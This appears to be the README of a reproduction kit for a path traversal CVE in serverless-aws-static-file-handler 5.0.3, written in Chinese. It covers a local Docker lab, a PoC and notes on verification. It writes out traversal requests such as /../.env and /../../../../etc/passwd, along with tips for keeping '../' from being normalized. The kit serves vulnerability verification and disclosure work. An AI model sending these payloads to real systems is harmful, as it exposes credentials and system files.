# serverless-aws-static-file-handler 5.0.3 —— CVE-2026-158273 路径遍历复现环境

本目录是 `CVE-2026-158273` 的复现交付：一个可一键导入的 Docker 镜像（`repro` 角色）+
PoC + 抓包证据 + 复现报告。结论看 `REPORT-CVE-2026-158273.md`，状态表见下方 STATUS 区块。

- 文档导航：
  - `REPORT-CVE-2026-158273.md` —— 复现报告（结论 / 判定依据 / 对照 / 边界）
  - `poc/cve-2026-158273.py` —— PoC（原始 socket 发 `../`，末行 `REPRO_VERDICT: PASS|FAIL|UNVERIFIED ...`）
  - `evidence/CVE-2026-158273.pcap` —— 本次验证的抓包（nonce 绑定，见 `MANIFEST.json`）
  - `evidence/SHA256SUMS`、`evidence/MAP.tsv` —— 证据校验和与抓包溯源
  - `docs/CVE-2026-158273-nvd-candidates.md` —— NVD/CVE.org 关键词扩展检索记录（selected=0）
  - `MANIFEST.json` —— 交付契约（镜像 digest、tar sha256/bytes、CVE 条目）

## 镜像内容

- 镜像标签：`serverless-aws-static-file-handler:5.0.3`（`MANIFEST.json` 的 `image.digest` 为准；
  用 `docker images` 查本机仓库前缀，交付文档不写字面量前缀）。
- 基础镜像 `docker.1ms.run/library/node:22-slim`；镜像内真实 npm 安装了
  `serverless-aws-static-file-handler@5.0.3`（`/app/vuln`）与 `@5.0.4`（`/app/fixed`）。
- 容器启动两个实例：
  - `0.0.0.0:8080` —— **5.0.3 受影响版**（漏洞实例）
  - `0.0.0.0:8081` —— **5.0.4 修复对照版**（同代码、同 docroot、同 secrets）
- 应用：`/app/src/server.js` 是真实包用法（`new StaticFileHandler("/app/public")` +
  `fileHandler.get(event, context)`），外包一层最小 API Gateway HTTP API (payload v2.0) 代理仿真
  （把 HTTP 请求行的 raw path 原样作为 `event.rawPath`）。
- 文件布局：docroot `/app/public`（`index.html`、`app.js`）；docroot 之外的「Lambda bundle 文件」
  `/app/secret.txt`、`/app/.env`、`/app/config/prod-secrets.json`、`/app/src/server.js`。
- 进程用户 root；无任何额外权限（无需 privileged/cap-add/device/host 网络）。

## 导入与校验

```bash
# tar 校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准（交付目录不保留 .tar.sha256）
python3 - <<'PY'
import json, hashlib, os, glob
m = json.load(open("MANIFEST.json"))
tar = glob.glob("*.tar")[0]
h = hashlib.sha256(open(tar, "rb").read()).hexdigest()
print(tar, os.path.getsize(tar), h)
print("match:", h == m["image"]["tar_sha256"] and os.path.getsize(tar) == m["image"]["tar_bytes"])
PY

docker load -i *.tar
docker images | grep serverless-aws-static-file-handler     # 查实际仓库前缀/标签/digest
```

## 启动

```bash
# 推荐：只绑 loopback，固定宿主端口（18180=5.0.3, 18181=5.0.4）
docker rm -f sfh-repro-503 2>/dev/null
docker run -d --name sfh-repro-503 \
    -p 127.0.0.1:18180:8080 -p 127.0.0.1:18181:8081 \
    serverless-aws-static-file-handler:5.0.3
docker logs sfh-repro-503
#   期望两行：
#   [serverless-aws-static-file-handler@5.0.4] listening on 0.0.0.0:8081 clientFilesPath=/app/public
#   [serverless-aws-static-file-handler@5.0.3] listening on 0.0.0.0:8080 clientFilesPath=/app/public

# 如果你改用 -P（随机端口）：每次重建都会重新分配，必须 docker port 现查：
docker run -d --name sfh-repro-503 -P serverless-aws-static-file-handler:5.0.3
docker port sfh-repro-503    # 8080/tcp -> 0.0.0.0:xxxxx ; 8081/tcp -> 0.0.0.0:yyyyy
# 注意：PoC 默认把「target 端口 + 1」当成修复版 5.0.4 的端口，
#       用 -P 时两者未必相邻，请显式传 --fixed-target host:yyyyy。
```

- 默认凭据：**无**（两个实例都不做认证，这正是漏洞前提：未认证攻击者即可发请求）。
- 可用环境变量：`PORT`（默认 8080/8081，由 `start.sh` 设定）、`CLIENT_FILES_PATH`（docroot，默认 `/app/public`）。

## 一键验证（应看到什么）

```bash
# 1) 正常静态文件：5.0.3 与 5.0.4 都应 200
curl --noproxy '*' -s -o /dev/null -w '5.0.3 /index.html=%{http_code}\n' http://127.0.0.1:18180/index.html
curl --noproxy '*' -s -o /dev/null -w '5.0.4 /index.html=%{http_code}\n' http://127.0.0.1:18181/index.html
# 2) 路径遍历：PoC 用原始 socket 发 GET /../secret.txt（curl 会规范化 ../，必须 --path-as-is 或直接用 PoC）
REPRO_NONCE=demo-0001 python3 poc/cve-2026-158273.py --target http://127.0.0.1:18180
#    期望末行 REPRO_VERDICT: PASS ...
#    期望看到 5.0.3 对 /../secret.txt、/../.env、/../config/prod-secrets.json、/../src/server.js、
#    /../../../../etc/passwd 返回 200 并回显 docroot 外内容；5.0.4 对同样路径返回 404 且不泄露。
```

严格验证（抓包 + nonce 绑定 + 回写 MANIFEST，需本 kit 的 `repro-verify.sh`）：

```bash
bash <kit>/scripts/repro-verify.sh poc/cve-2026-158273.py --project . \
    --target http://127.0.0.1:18180 --cve CVE-2026-158273 \
    --capture-filter "tcp port 18180 or tcp port 18181" --iface lo --force --update-manifest
# 末行应为 REPRO_VERIFY: PASS
```

## 已知现象 / 非直觉的坑

- **必须用原始请求行发 `../`**：`curl` 等客户端默认会规范化路径段，`curl http://host/../secret.txt`
  实际发出去的是 `/secret.txt`。PoC 用 raw socket 直接发请求行；手测时给 curl 加 `--path-as-is`。
- **percent 编码的 `%2e%2e` 不生效**：`path.join` 不做 percent-decode，`GET /%2e%2e/secret.txt` 返回 404。
- **5.0.4 的 404 响应体里会出现文件名 basename**（`File secret.txt does not exist`），这是库的
  默认错误页（避免泄露完整本地路径），不含文件内容。
- **抓包（WSL2 本机）**：`--iface any` 抓不到 loopback（0 帧），必须 `--iface lo`；dumpcap 在 `lo` 上
  对「同一瞬间连发」的短连接容易丢包（pcap 可能只有 0/5/8 帧 → `repro-verify` 判 FAIL，这不是漏洞现象）。
  PoC 已内置：启动后先等 1.5s，每个请求之间留 80ms。
- **`/../.env` 的 Content-Type 是 `application/octet-stream`**（`mime-types` 不认 `.env`），响应仍可读。
- 容器里 root 可读 `/etc/passwd`；真实 Lambda 里对应的是函数包内的可读文件。

## 安全声明

- 两个实例**没有任何认证**，且 5.0.3 实例存在路径遍历，可读取容器内进程可读文件。
- 镜像/容器**仅限本地实验**：请只绑 `127.0.0.1`（如上），**严禁暴露到公网或不可信网络**；
  不要在该容器里放真实凭据（本镜像的 `secret.txt`/`.env`/`prod-secrets.json` 都是复现用假标记）。
- 实验结束后 `docker rm -f sfh-repro-503`。

## 这个环境不展示什么（边界）

- 没有真实 AWS API Gateway / Lambda / CloudFront：外层是 API Gateway HTTP API (payload v2.0) 最小仿真，
  把请求行 raw path 原样放进 `event.rawPath`（与 HTTP API rawPath 语义一致），**不模拟**网关侧对 `..`
  的规范化/拦截；真实部署能否被这一步打中取决于集成方式（API Gateway HTTP API rawPath / REST API
  pathParameters `{proxy+}` / Lambda Function URL / CloudFront）。
- 只验证了库的 `get()`（V2 rawPath 分支）这一条代码路径；未测 V1 `pathParameters` 分支、
  `customErrorPagePath`、Mustache 渲染与二进制响应分支。
- 未在真实 Lambda 运行时/只读文件系统上复跑；镜像里 Node 为 22（包要求 >= 20）。
- 只做单种子复现：扩展检索 selected=0（见 `docs/CVE-2026-158273-nvd-candidates.md`）。

## 复现结果（STATUS）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-158273 | PASS | 100 | evidence/CVE-2026-158273.pcap | poc/cve-2026-158273.py | REPORT-CVE-2026-158273.md | serverless-aws-static-file-handler 5.0.3 的 StaticFileHandler.get() 在 /../secret.txt、/../.env、/../config/prod-secrets.json、/../src/server.js、/../../../../etc/passwd 上均返回 200 并回显 docroot 外内容（TRAVERSAL-PROOF / ENV-DB-PASSWORD-PROOF / CONFIG-APIKEY-PROOF / 应用源码 / root:x:0:0）；对照：/index.html 正常 200、/nope.html 404、5.0.4 修复版对同样遍历路径 404 且不泄露、5.0.4 正常静态文件仍 200 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
